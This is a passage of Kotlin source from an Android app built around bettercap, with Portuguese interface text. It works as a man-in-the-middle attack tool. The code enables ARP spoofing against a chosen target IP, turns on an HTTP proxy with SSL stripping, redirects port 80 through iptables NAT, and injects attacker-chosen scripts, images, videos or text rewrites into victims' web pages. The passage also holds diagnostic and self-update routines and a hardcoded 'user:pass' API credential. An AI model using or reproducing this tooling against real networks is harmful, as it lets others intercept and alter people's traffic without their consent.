        val js = "(function(){var PAIRS=[];try{PAIRS=JSON.parse($p);}catch(e){PAIRS=[];}var RES=[];for(var i=0;i<PAIRS.length;i++){var o=PAIRS[i][0],r=PAIRS[i][1];if(!o)continue;var re=null;try{re=new RegExp(o,'g');}catch(e2){re=null;}RES.push({o:o,r:r,re:re});}function ap(s){if(!s)return s;var out=s;for(var i=0;i<RES.length;i++){var x=RES[i];try{if(x.re)out=out.replace(x.re,x.r);else out=out.split(x.o).join(x.r);}catch(e){}}return out;}function wk(n){if(!n)return;if(n.nodeType===3){var v=n.nodeValue;if(v){var nv=ap(v);if(nv!==v)n.nodeValue=nv;}}else if(n.nodeType===1){var t=n.nodeName;if(t==='SCRIPT'||t==='STYLE'||t==='NOSCRIPT'||t==='TEXTAREA')return;for(var j=0;j<n.childNodes.length;j++)wk(n.childNodes[j]);}}function run(){wk(document.body||document.documentElement);if(document.title){var nt=ap(document.title);if(nt!==document.title)document.title=nt;}}if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',run);else run();window.addEventListener('load',run);setInterval(run,1500);})();"
        return "<script>" + sanitizeInlineScript(js) + "</script>"
    }

    private fun activateReplaceMode(mode: String, targetIp: String?) {
        try {
            if (!startReplacementServerIfNeeded()) throw RuntimeException("Nao foi possivel iniciar servidor de midia")
            val ip = getLocalIpAddress()
            val baseUrl = "http://$ip:$mediaServerPort"
            val injectHtml = when (mode) {
                "image" -> {
                    val fn = prefs.getString("img_file", "") ?: ""
                    if (fn.isEmpty() || !File(replaceDir, fn).exists()) throw RuntimeException("Escolha uma imagem primeiro")
                    buildImageInjectHtml("$baseUrl/$fn")
                }
                "video" -> {
                    val fn = prefs.getString("vid_file", "") ?: ""
                    if (fn.isEmpty() || !File(replaceDir, fn).exists()) throw RuntimeException("Escolha um video primeiro")
                    buildVideoInjectHtml("$baseUrl/$fn")
                }
                "script" -> {
                    val f = File(replaceDir, "repl_script.js")
                    if (!f.exists()) throw RuntimeException("Escolha ou digite um script JS")
                    "<script>" + sanitizeInlineScript(f.readText(Charsets.UTF_8)) + "</script>"
                }
                "custom" -> {
                    val pairs = prefs.getString("custom_pairs", "") ?: ""
                    if (pairs.isEmpty() || pairs == "[]") throw RuntimeException("Filtro personalizado vazio")
                    buildCustomFilterInjectHtml(pairs)
                }
                else -> throw RuntimeException("Modo invalido")
            }

            val lit = JSONObject.quote(injectHtml).replace("\u2028", "\\u2028").replace("\u2029", "\\u2029")
            val proxyScript = """
                function onRequest(req, res) {
                    try {
                        if (req.Headers) {
                            for (var k in req.Headers) if (k) {
                                var lk = k.toLowerCase();
                                if (lk === 'accept-encoding' || lk === 'if-modified-since' || lk === 'if-none-match') delete req.Headers[k];
                            }
                            req.Headers['Accept-Encoding'] = 'identity';
                        }
                    } catch (e) {}
                }
                var __I = $lit;
                function onResponse(req, res) {
                    try {
                        var ct = res.ContentType || '';
                        if (ct.indexOf('text/html') === -1) return;
                        var body = res.ReadBody(); if (!body) return;
                        var low = body.toLowerCase(); var pos = low.lastIndexOf('</body>');
                        if (pos !== -1) body = body.substring(0, pos) + __I + body.substring(pos);
                        else { var p2 = low.lastIndexOf('</html>'); body = p2 !== -1 ? body.substring(0, p2) + __I + body.substring(p2) : body + __I; }
                        res.Body = body;
                        if (res.Headers) for (var k2 in res.Headers) if (k2) {
                            var lk2 = k2.toLowerCase();
                            if (lk2 === 'content-length' || lk2 === 'content-encoding' || lk2 === 'transfer-encoding') delete res.Headers[k2];
                        }
                    } catch (e2) {}
                }
            """.trimIndent()

            val sf = File(cacheDir, "replace.js"); sf.writeText(proxyScript, Charsets.UTF_8)
            val cp = trySuCommand("export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; mkdir -p /data/local/tmp && cp \"${sf.absolutePath}\" /data/local/tmp/replace.js && chmod 644 /data/local/tmp/replace.js")
            if (!cp.ok) throw RuntimeException("Falha ao copiar replace.js: ${cp.output.trim()}")

            if (!targetIp.isNullOrEmpty()) sendBettercapCommand("set arp.spoof.targets $targetIp") else sendBettercapCommand("set arp.spoof.targets")
            sendBettercapCommand("set arp.spoof.forwarding true")
            sendBettercapCommand("set arp.spoof.internal true")
            sendBettercapCommand("set arp.spoof.fullduplex false")
            sendBettercapCommand("set http.proxy.address 0.0.0.0")
            sendBettercapCommand("set http.proxy.port 8080")
            sendBettercapCommand("set http.proxy.redirect false")
            sendBettercapCommand("set http.proxy.script /data/local/tmp/replace.js")
            sendBettercapCommand("set http.proxy.sslstrip true")
            sendBettercapCommand("http.proxy off")
            sendBettercapCommand("arp.spoof off")
            sendBettercapCommand("net.probe on")
            sendBettercapCommand("http.proxy on")
            sendBettercapCommand("arp.spoof on")

            val iface = trySuCommand("export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; ip route 2>/dev/null | awk '/^default/ {print \$5; exit}'").output.trim().ifEmpty { "eth0" }
            val fw = """
                export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH;
                echo 1 > /proc/sys/net/ipv4/ip_forward;
                echo 0 > /proc/sys/net/ipv4/conf/all/rp_filter;
                echo 0 > /proc/sys/net/ipv4/conf/default/rp_filter;
                iptables -P FORWARD ACCEPT;
                iptables -t nat -D PREROUTING -i $iface -p tcp --dport 80 -j REDIRECT --to-port 8080 2>/dev/null || true;
                iptables -t nat -A PREROUTING -i $iface -p tcp --dport 80 -j REDIRECT --to-port 8080;
                iptables -t nat -D POSTROUTING -o $iface -j MASQUERADE 2>/dev/null || true;
                iptables -t nat -A POSTROUTING -o $iface -j MASQUERADE;
            """.trimIndent()
            val fr = trySuCommand(fw)
            Log.i(TAG, "fw setup ok=${fr.ok} out=${fr.output.trim()}")
            try { File(cacheDir, "bettercap-api.log").appendText("[FW] iface=$iface ok=${fr.ok} out=${fr.output.trim()}\n") } catch (_: Throwable) {}

            replaceActive = true; replaceMode = mode
            prefs.edit().putBoolean("active", true).putString("mode", mode).apply()
            val tLabel = targetIp ?: "todos"
            runOnUiThread { updateReplaceButtonStateJs(); Toast.makeText(this, "Ativado: $mode (alvo: $tLabel)", Toast.LENGTH_SHORT).show() }
        } catch (t: Throwable) {
            Log.e(TAG, "activateReplaceMode", t)
            try { File(cacheDir, "bettercap-api.log").appendText("[ACTIVATE_ERR] ${t.message}\n") } catch (_: Throwable) {}
            runOnUiThread { Toast.makeText(this, "Erro ao ativar: ${t.message}", Toast.LENGTH_LONG).show() }
        }
    }

    private fun deactivateReplace() {
        Thread {
            try {
                sendBettercapCommand("http.proxy off")
                sendBettercapCommand("arp.spoof off")
            } catch (_: Throwable) {}
            val iface = trySuCommand("export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; ip route 2>/dev/null | awk '/^default/ {print \$5; exit}'").output.trim().ifEmpty { "eth0" }
            val clean = """
                export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH;
                iptables -t nat -D PREROUTING -i $iface -p tcp --dport 80 -j REDIRECT --to-port 8080 2>/dev/null || true;
                iptables -t nat -D POSTROUTING -o $iface -j MASQUERADE 2>/dev/null || true;
            """.trimIndent()
            trySuCommand(clean)
            replaceActive = false; replaceMode = ""
            prefs.edit().putBoolean("active", false).putString("mode", "").apply()
            runOnUiThread { updateReplaceButtonStateJs(); Toast.makeText(this, "Substituicao desativada", Toast.LENGTH_SHORT).show() }
        }.start()
    }

    private fun sendBettercapCommand(cmd: String): Boolean {
        return try {
            val c = (URL("http://127.0.0.1:$API_PORT/api/session").openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"; doOutput = true; connectTimeout = 5000; readTimeout = 10000
                setRequestProperty("Content-Type", "application/json")
                setRequestProperty("Authorization", "Basic " + Base64.encodeToString("user:pass".toByteArray(), Base64.NO_WRAP))
            }
            c.outputStream.use { it.write(JSONObject().put("cmd", cmd).toString().toByteArray(Charsets.UTF_8)) }
            val code = c.responseCode
            val body = (if (code in 200..299) c.inputStream else c.errorStream)
                ?.bufferedReader()?.use { it.readText() } ?: ""
            c.disconnect()
            Log.i(TAG, "BC_CMD [$code] $cmd => $body")
            try {
                val apiLogFile = File(cacheDir, "bettercap-api.log")
                if (apiLogFile.exists() && apiLogFile.length() > 2_000_000) apiLogFile.writeText("")
                apiLogFile.appendText("[$code] $cmd => $body\n")
            } catch (_: Throwable) {}
            code in 200..299 && !body.contains("\"success\":false")
        } catch (t: Throwable) {
            Log.e(TAG, "BC_CMD ERR $cmd: ${t.message}")
            try { File(cacheDir, "bettercap-api.log").appendText("ERR $cmd => ${t.message}\n") } catch (_: Throwable) {}
            false
        }
    }

    private fun updateReplaceButtonStateJs() {
        try { webView.evaluateJavascript("if(window.setReplaceButtonActive)window.setReplaceButtonActive(${if (replaceActive) "true" else "false"});", null) } catch (_: Throwable) {}
    }

    private fun createUpdateDialog(): AlertDialog {
        val d = resources.displayMetrics.density
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding((24 * d).toInt(), (16 * d).toInt(), (24 * d).toInt(), (16 * d).toInt()) }
        updateStatusText = TextView(this).apply { text = "Consultando GitHub..."; textSize = 14f }
        updateProgressBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100; progress = 0
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply { topMargin = (16 * d).toInt() }
        }
        layout.addView(updateStatusText); layout.addView(updateProgressBar)
        val dlg = AlertDialog.Builder(this).setTitle("Atualizacao de APK").setView(layout).setCancelable(false).setPositiveButton("OK", null).create()
        dlg.setOnShowListener { dlg.getButton(DialogInterface.BUTTON_POSITIVE)?.apply { isEnabled = false; setOnClickListener { dlg.dismiss() } } }
        updateDialog = dlg; return dlg
    }

    private fun updateDialogUi(percent: Int?, msg: String, enableOk: Boolean = false, indeterminate: Boolean = false) {
        runOnUiThread {
            if (isFinishing || isDestroyed) return@runOnUiThread
            val dlg = updateDialog ?: return@runOnUiThread
            if (!dlg.isShowing) try { dlg.show() } catch (_: Throwable) { return@runOnUiThread }
            updateStatusText?.text = msg
            updateProgressBar?.apply { isIndeterminate = indeterminate; if (!indeterminate && percent != null) progress = percent.coerceIn(0, 100) }
            dlg.getButton(DialogInterface.BUTTON_POSITIVE)?.isEnabled = enableOk
            if (enableOk) dlg.setCancelable(true)
        }
    }

    private fun launchSystemInstaller(apkFile: File) {
        runOnUiThread {
            try {
                val uri = FileProvider.getUriForFile(this, "$packageName.fileprovider", apkFile)
                startActivity(Intent(Intent.ACTION_VIEW).apply { setDataAndType(uri, "application/vnd.android.package-archive"); addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION or Intent.FLAG_ACTIVITY_NEW_TASK) })
                updateDialogUi(100, "Instalador aberto.\nConfirme na tela.", true, false)
            } catch (t: Throwable) { updateDialogUi(null, "Falha ao abrir instalador: ${t.message}", true, false) }
        }
    }

    private fun performApkUpdateCheck() {
        try {
            updateDialogUi(null, "Consultando GitHub...", indeterminate = true)
            val c = (URL("https://api.github.com/repos/fabinhojcr/bettercap/releases/latest").openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"; setRequestProperty("User-Agent", "BettercapAndroidPort"); setRequestProperty("Accept", "application/vnd.github+json")
                connectTimeout = 15000; readTimeout = 20000
            }
            val code = c.responseCode
            val body = (if (code in 200..299) c.inputStream else c.errorStream)?.bufferedReader()?.use { it.readText() } ?: ""
            c.disconnect()
            if (code !in 200..299) throw RuntimeException("GitHub HTTP $code")
            val json = JSONObject(body)
            val tag = json.optString("tag_name", ""); val name = json.optString("name", "")
            val assets = json.optJSONArray("assets"); var url = ""; var fn = ""
            if (assets != null) for (i in 0 until assets.length()) {
                val a = assets.getJSONObject(i); val n = a.optString("name", "")
                if (n.endsWith(".apk")) { url = a.optString("browser_download_url", ""); fn = n; break }
            }
            if (url.isEmpty()) throw RuntimeException("Nenhum APK na release '$tag'")
            val rx = Regex("(\\d+)")
            val remote = rx.find(name)?.groupValues?.get(1)?.toLongOrNull() ?: rx.find(tag)?.groupValues?.get(1)?.toLongOrNull() ?: 0L
            val pi = packageManager.getPackageInfo(packageName, 0)
            val cur = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) pi.longVersionCode else { @Suppress("DEPRECATION") pi.versionCode.toLong() }
            if (remote in 1..cur) { updateDialogUi(100, "Sem atualizacoes.\nInstalado: $cur\nGitHub: $remote", true, false); return }

            val apk = File(filesDir, "update.apk"); if (apk.exists()) apk.delete()
            val dl = (URL(url).openConnection() as HttpURLConnection).apply { requestMethod = "GET"; setRequestProperty("User-Agent", "BettercapAndroidPort"); connectTimeout = 20000; readTimeout = 120000; instanceFollowRedirects = true }
            dl.inputStream.use { inp ->
                FileOutputStream(apk).use { out ->
                    val total = dl.contentLengthLong; val buf = ByteArray(65536); var got = 0L; var lastT = 0L; var lastP = -1
                    while (true) {
                        val n = inp.read(buf); if (n <= 0) break
                        out.write(buf, 0, n); got += n
                        if (total > 0) {
                            val p = ((got * 100) / total).toInt().coerceIn(0, 100)
                            val now = System.currentTimeMillis()
                            if (p != lastP && (now - lastT >= 150 || p == 100)) {
                                lastP = p; lastT = now
                                updateDialogUi(p, String.format(Locale.getDefault(), "Baixando %s...\n%.1f/%.1f MB (%d%%)", name, got / 1048576.0, total / 1048576.0, p), false, false)
                            }
                        }
                    }
                }
            }
            dl.disconnect()
            updateDialogUi(100, "Download concluido.", false, false)
            if (trySuCommand("id").ok) {
                updateDialogUi(null, "Instalando via root...", false, true)
                val r = trySuCommand("cp \"${apk.absolutePath}\" /data/local/tmp/update.apk && chmod 644 /data/local/tmp/update.apk && pm install -r /data/local/tmp/update.apk")
                if (r.ok) updateDialogUi(100, "Instalado via root!\nFeche e abra o app.", true, false)
                else { updateDialogUi(null, "Falha no root. Abrindo instalador...", false, false); launchSystemInstaller(apk) }
            } else { updateDialogUi(100, "Abrindo instalador...", false, false); launchSystemInstaller(apk) }
        } catch (t: Throwable) {
            Log.e(TAG, "performApkUpdateCheck", t)
            updateDialogUi(null, "Erro: ${t.message}", true, false)
        } finally { updateInProgress = false }
    }

    data class SuResult(val ok: Boolean, val binary: String, val exit: Int, val output: String)
    private fun trySuCommand(cmd: String): SuResult {
        var last = SuResult(false, "", -1, "nenhum su")
        for (bin in listOf("/system/bin/su", "/system/xbin/su", "/sbin/su", "/su/bin/su", "/debug_ramdisk/su", "su")) {
            try {
                val p = ProcessBuilder(bin, "-c", cmd).redirectErrorStream(true).start()
                val out = p.inputStream.bufferedReader().readText(); val ex = p.waitFor()
                last = SuResult(ex == 0, bin, ex, out); if (ex == 0) return last
            } catch (_: Throwable) {}
        }
        return last
    }

    private fun collectDiagnostics(): String {
        val sb = StringBuilder()
        sb.appendLine("== DISPOSITIVO ==")
        sb.appendLine("ABIs: " + Build.SUPPORTED_ABIS.joinToString())
        sb.appendLine("Android: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})")
        sb.appendLine("IP local: ${getLocalIpAddress()}  MediaPort: $mediaServerPort")
        val id = trySuCommand("id")
        sb.appendLine("== SU == bin=${id.binary} exit=${id.exit} out=${id.output.trim()}")
        val diag = "export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; " +
                "echo '--ip_forward--'; cat /proc/sys/net/ipv4/ip_forward; " +
                "echo '--replace.js--'; ls -la /data/local/tmp/replace.js 2>&1; " +
                "echo '--nat--'; iptables -t nat -L PREROUTING -n 2>&1 | head -15; " +
                "echo '--fwd--'; iptables -L FORWARD -n 2>&1 | head -15; " +
                "echo '--ps--'; ps -A | grep bettercap 2>&1 || echo sem_processo; " +
                "echo '--log--'; tail -n 30 /data/local/tmp/bettercap.log 2>&1 || echo sem_log"
        sb.appendLine("== DIAG =="); sb.appendLine(trySuCommand(diag).output.trim())
        if (lastStartupError.isNotEmpty()) sb.appendLine("== ULTIMO ERRO ==\n$lastStartupError")
        return sb.toString()
    }

    private fun collectFullDiagnostics(): String {
        val apiLog = File(cacheDir, "bettercap-api.log").absolutePath
        val cmd = """
            export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH;
            echo "=== DATE ==="; date;
            echo "=== IP ADDR ==="; ip addr 2>&1;
            echo "=== IP ROUTE ==="; ip route 2>&1;
            echo "=== IP NEIGH ==="; ip neigh 2>&1;
            echo "=== IP_FORWARD ==="; cat /proc/sys/net/ipv4/ip_forward 2>&1;
            echo "=== RP_FILTER ==="; for f in /proc/sys/net/ipv4/conf/*/rp_filter; do echo "${'$'}f=$(cat ${'$'}f 2>/dev/null)"; done;
            echo "=== IPTABLES FILTER ==="; iptables -L -n -v 2>&1;
            echo "=== IPTABLES NAT ==="; iptables -t nat -L -n -v 2>&1;
            echo "=== IPTABLES SAVE NAT ==="; iptables-save -t nat 2>&1 | head -n 80;
            echo "=== NFT ==="; nft list ruleset 2>&1 | head -n 80;
            echo "=== BETTERCAP LOG ==="; tail -n 100 /data/local/tmp/bettercap.log 2>&1;
            echo "=== API CACHE LOG ==="; tail -n 120 '$apiLog' 2>&1;
            echo "=== PS ==="; ps -A | grep -i bettercap 2>&1;
            echo "=== LOGCAT CONT LOG ==="; tail -n 300 /data/local/tmp/logcat_cont.log 2>&1;
            echo "=== LOGCAT SNAPSHOT ==="; logcat -d -t 1000 -v time 2>&1 | grep -iE 'Bettercap|BC_CMD|arp|proxy|iptables|netd|forward|martian|rp_filter|Replace|fw setup|iface=' | tail -n 200;
            echo "=== DMESG ==="; dmesg 2>&1 | tail -n 100;
        """.trimIndent()
        val r = trySuCommand(cmd)
        val sb = StringBuilder()
        sb.appendLine("== DISPOSITIVO ==")
        sb.appendLine("ABIs: " + Build.SUPPORTED_ABIS.joinToString())
        sb.appendLine("Android: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})")
        sb.appendLine("IP local: ${getLocalIpAddress()}  MediaPort: $mediaServerPort")
        sb.appendLine("replaceActive=$replaceActive replaceMode=$replaceMode")
        sb.appendLine("logcatActive=$logcatActive")
        sb.appendLine("SU ok=${r.ok} bin=${r.binary} exit=${r.exit}")
        sb.appendLine(r.output)
        if (lastStartupError.isNotEmpty()) sb.appendLine("== ULTIMO ERRO ==\n$lastStartupError")
        return sb.toString()
    }

    private fun saveFileToDownloads(filename: String, content: String): String {
        val tmp = File(cacheDir, filename)
        tmp.writeText(content, Charsets.UTF_8)
        val candidates = listOf(
            "/sdcard/Download/$filename",
            "/sdcard/Downloads/$filename",
            "/storage/emulated/0/Download/$filename",
            "/storage/emulated/0/Downloads/$filename",
            "/mnt/sdcard/Download/$filename",
            "/mnt/sdcard/Downloads/$filename"
        )
        for (candidate in candidates) {
            val dir = candidate.substringBeforeLast('/')
            val cmd = "export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH; " +
                    "mkdir -p '$dir' 2>/dev/null; " +
                    "cp '${tmp.absolutePath}' '$candidate' 2>/dev/null && chmod 644 '$candidate' 2>/dev/null && echo OK"
            val r = trySuCommand(cmd)
            if (r.ok && r.output.contains("OK")) return candidate
        }
        return tmp.absolutePath
    }

    private fun showLogcatDialog() {
        Thread {
            val out = collectFullDiagnostics()
            val savedPath = saveFileToDownloads("diag_bettercap.txt", out)
            runOnUiThread {
                if (isFinishing || isDestroyed) return@runOnUiThread
                val d = resources.displayMetrics.density
                fun dp(v: Int) = (v * d).toInt()
                val root = LinearLayout(this).apply {
                    orientation = LinearLayout.VERTICAL
                    setBackgroundColor(Color.parseColor("#101214"))
                    setPadding(dp(10), dp(10), dp(10), dp(10))
                }
                val status = TextView(this).apply {
                    text = if (logcatActive) "Logcat contínuo: ATIVO" else "Logcat contínuo: PARADO"
                    setTextColor(if (logcatActive) Color.parseColor("#00D492") else Color.parseColor("#FFAA00"))
                    textSize = 13f
                    setTypeface(Typeface.DEFAULT, Typeface.BOLD)
                    setPadding(dp(4), 0, dp(4), dp(8))
                }
                root.addView(status)
                val tv = TextView(this).apply {
                    text = out
                    setTextColor(Color.parseColor("#E8EAED"))
                    textSize = 11f
                    typeface = Typeface.MONOSPACE
                    setTextIsSelectable(true)
                    setPadding(dp(8), dp(8), dp(8), dp(8))
                }
                val scroll = ScrollView(this).apply {
                    layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(360))
                    addView(tv)
                }
                root.addView(scroll)

                val row1 = LinearLayout(this).apply {
                    orientation = LinearLayout.HORIZONTAL
                    setPadding(0, dp(8), 0, 0)
                }
                row1.addView(Button(this).apply {
                    text = if (logcatActive) "Parar Logcat" else "Iniciar Logcat"
                    layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                    setOnClickListener {
                        if (logcatActive) stopContinuousLogcat(saveDump = true) else startContinuousLogcat()
                    }
                })
                row1.addView(Button(this).apply {
                    text = "Copiar"
                    layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                    setOnClickListener {
                        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                        cm.setPrimaryClip(ClipData.newPlainText("diag", out))
                        Toast.makeText(this@MainActivity, "Diagnostico copiado", Toast.LENGTH_SHORT).show()
                    }
                })
                row1.addView(Button(this).apply {
                    text = "Salvar"
                    layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                    setOnClickListener {
                        Thread {
                            val p = saveFileToDownloads("diag_bettercap.txt", out)
                            runOnUiThread { Toast.makeText(this@MainActivity, "Salvo em: $p", Toast.LENGTH_LONG).show() }
                        }.start()
                    }
                })
                root.addView(row1)

                val closeBtn = Button(this).apply { text = "Fechar" }
                root.addView(closeBtn)

                val dlg = AlertDialog.Builder(this)
                    .setTitle("Logcat / Rede\nSalvo em: $savedPath")
                    .setView(root)
                    .setNegativeButton("Fechar", null)
                    .create()
                closeBtn.setOnClickListener { dlg.dismiss() }
                logcatDialog = dlg
                dlg.setOnDismissListener { logcatDialog = null }
                dlg.show()
            }
        }.start()
    }

    override fun onDestroy() {
        try { updateDialog?.dismiss() } catch (_: Throwable) {}
        try { logcatDialog?.dismiss() } catch (_: Throwable) {}
        if (!isChangingConfigurations) {
            stopBettercap()
            if (logcatActive) {
                trySuCommand("export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; pkill -f 'logcat.*logcat_cont' 2>/dev/null || true")
                logcatActive = false
            }
            try { previewServer?.stop() } catch (_: Throwable) {}
            try { mockApiServer?.stop() } catch (_: Throwable) {}
            try { mediaServer?.stop() } catch (_: Throwable) {}
        }
        super.onDestroy()
    }

    private fun stopBettercap() {
        if (replaceActive) { sendBettercapCommand("http.proxy off"); sendBettercapCommand("arp.spoof off") }
        trySuCommand("pkill bettercap 2>&1 || killall bettercap 2>&1 || true")
    }

    private fun closeAndExit() {
        if (logcatActive) {
            trySuCommand("export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:\$PATH; pkill -f 'logcat.*logcat_cont' 2>/dev/null || true")
            logcatActive = false
        }
        stopBettercap()
        try { previewServer?.stop() } catch (_: Throwable) {}
        try { mockApiServer?.stop() } catch (_: Throwable) {}
        try { mediaServer?.stop() } catch (_: Throwable) {}
        finish()
    }

    private fun showCloseConfirmation() {
        AlertDialog.Builder(this).setTitle("Fechar Bettercap?").setMessage("O motor Bettercap sera encerrado e o app fechado.")
            .setPositiveButton("Fechar") { _, _ -> closeAndExit() }.setNegativeButton("Cancelar", null).show()
    }

    private fun injectHydraHooks() {
        val initActive = if (replaceActive) "true" else "false"
        val js = """
            (function(){
                window.setReplaceButtonActive = function(a){
                    var li=document.getElementById('bc-btn-replace-li'); if(!li)return;
                    var x=li.querySelector('a'); if(!x)return;
                    x.setAttribute('data-state', a?'on':'off');
                    if(a){ if(x.classList) x.classList.add('bc-extra-on'); } else { if(x.classList) x.classList.remove('bc-extra-on'); }
                };
                if(!document.getElementById('android-close-btn')){
                    var b=document.createElement('button'); b.id='android-close-btn'; b.textContent='\u2715'; b.title='Fechar app';
                    b.style.cssText='position:fixed;bottom:12px;right:12px;z-index:2147483647;width:44px;height:44px;border-radius:50%;background:rgba(200,50,50,0.9);color:#fff;border:none;font-size:20px;font-weight:bold;box-shadow:0 2px 8px rgba(0,0,0,0.5);cursor:pointer;opacity:0.85;';
                    b.onclick=function(){ Android.closeApp(); }; document.body.appendChild(b);
                }
                if(!document.getElementById('android-logcat-btn')){
                    var lb=document.createElement('button'); lb.id='android-logcat-btn'; lb.textContent='LOG'; lb.title='Logcat / Diagnostico de rede';
                    lb.style.cssText='position:fixed;bottom:64px;right:12px;z-index:2147483647;width:44px;height:44px;border-radius:50%;background:rgba(0,150,200,0.9);color:#fff;border:none;font-size:12px;font-weight:bold;box-shadow:0 2px 8px rgba(0,0,0,0.5);cursor:pointer;opacity:0.85;';
                    lb.onclick=function(){ Android.openLogcat(); }; document.body.appendChild(lb);
                }
                if(window.__bcUpdateHooked) return; window.__bcUpdateHooked=true;
                var oo=XMLHttpRequest.prototype.open, os=XMLHttpRequest.prototype.send;
                XMLHttpRequest.prototype.open=function(m,u){ this.__m=m; this.__u=u; return oo.apply(this,arguments); };
                XMLHttpRequest.prototype.send=function(body){
                    try{ if(this.__m && String(this.__m).toUpperCase()==='POST' && this.__u && String(this.__u).indexOf('/api/session')!==-1 && body && String(body).indexOf('update.check')!==-1){ if(window.Android && Android.checkForApkUpdate) Android.checkForApkUpdate(); } }catch(e){}
                    return os.apply(this,arguments);
                };
                if(window.fetch){
                    var of=window.fetch;
                    window.fetch=function(input,init){
                        try{ var u=typeof input==='string'?input:(input&&input.url)||''; var b=init&&init.body?String(init.body):''; if(u.indexOf('/api/session')!==-1 && b.indexOf('update.check')!==-1){ if(window.Android && Android.checkForApkUpdate) Android.checkForApkUpdate(); } }catch(e){}
                        return of.apply(this,arguments);
                    };
                }
                function scmd(c){ fetch('http://127.0.0.1:8081/api/session',{ method:'POST', headers:{'Content-Type':'application/json','Authorization':'Basic '+btoa('user:pass')}, body:JSON.stringify({cmd:c}) }).catch(function(){}); }
                if(!document.getElementById('bc-extra-style')){
                    var st=document.createElement('style'); st.id='bc-extra-style';
                    st.textContent='.bc-extra-on{color:#4da6ff !important;}.bc-extra-on i{color:#4da6ff !important;} ui-main-header ul.navbar-nav{flex-wrap:wrap !important;} ui-main-header ul.navbar-nav li.nav-item>a.nav-link{display:flex !important;flex-direction:column !important;align-items:center !important;justify-content:flex-start !important;text-align:center !important;padding:4px 5px !important;min-width:50px !important;height:auto !important;line-height:1.15 !important;} ui-main-header ul.navbar-nav li.nav-item>a.nav-link>i{margin:0 0 3px 0 !important;font-size:18px !important;display:inline-block !important;} ui-main-header ul.navbar-nav li.nav-item>a.nav-link .nav-text{display:block !important;visibility:visible !important;opacity:1 !important;font-size:10px !important;line-height:1.1 !important;color:inherit !important;margin:0 !important;padding:0 !important;white-space:nowrap !important;}';
                    document.head.appendChild(st);
                }
                function txt(el){
                    if(!el) return '';
                    var c=el.cloneNode(true);
                    var bs=c.querySelectorAll('.badge,.badge-pill,[class*="badge"]'); for(var i=0;i<bs.length;i++) if(bs[i].parentNode) bs[i].parentNode.removeChild(bs[i]);
                    var is=c.querySelectorAll('i'); for(var j=0;j<is.length;j++) if(is[j].parentNode) is[j].parentNode.removeChild(is[j]);
                    return (c.textContent||'').trim();
                }
                var nm={'fa-terminal':'Events','fa-sitemap':'LAN','fa-network-wired':'LAN','fa-wifi':'WiFi','fa-bluetooth':'BLE','fa-bluetooth-b':'BLE','fa-keyboard':'HID','fa-car':'CAN','fa-globe':'GPS','fa-satellite':'GPS','fa-scroll':'Caplets','fa-file':'Caplets','fa-file-alt':'Caplets','fa-cogs':'Advanced','fa-cog':'Advanced','fa-sign-out-alt':'Logout','fa-sign-out':'Logout'};
                function labels(){
                    var h=document.querySelector('ui-main-header'); if(!h) return;
                    var its=h.querySelectorAll('ul.navbar-nav li.nav-item');
                    for(var i=0;i<its.length;i++){
                        var li=its[i], a=li.querySelector('a.nav-link')||li.querySelector('a'); if(!a) continue;
                        var ex=a.querySelector('.nav-text'), t='';
                        if(li.id==='bc-btn-http-li') t='HTTP'; else if(li.id==='bc-btn-sniff-li') t='Sniff'; else if(li.id==='bc-btn-arp-li') t='ARP'; else if(li.id==='bc-btn-dns-li') t='DNS'; else if(li.id==='bc-btn-https-li') t='HTTPS'; else if(li.id==='bc-btn-any-li') t='Any'; else if(li.id==='bc-btn-tcp-li') t='TCP'; else if(li.id==='bc-btn-replace-li') t='Replace'; else if(li.getAttribute('data-bc-label')) t=li.getAttribute('data-bc-label'); else if(ex && (ex.textContent||'').trim().length>0) t=(ex.textContent||'').trim(); else t=txt(li);
                        if(!t){ var ic=li.querySelector('i'); if(ic && ic.className){ var cs=ic.className.split(/\s+/); for(var k=0;k<cs.length;k++){ if(nm[cs[k]]){t=nm[cs[k]];break;} for(var q in nm) if(cs[k].indexOf(q)===0){t=nm[q];break;} } } }
                        if(t){ var lb=a.querySelector('.nav-text'); if(!lb){ var sp=a.querySelectorAll('span'); for(var s=0;s<sp.length;s++){ if((sp[s].className||'').indexOf('badge')!==-1) continue; if(sp[s].querySelector('i')) continue; if((sp[s].textContent||'').trim().length>0){lb=sp[s];break;} } } if(!lb){ lb=document.createElement('span'); lb.className='nav-text'; a.appendChild(lb); } lb.textContent=t; lb.style.display='block'; }
                    }
                }
                function add(){
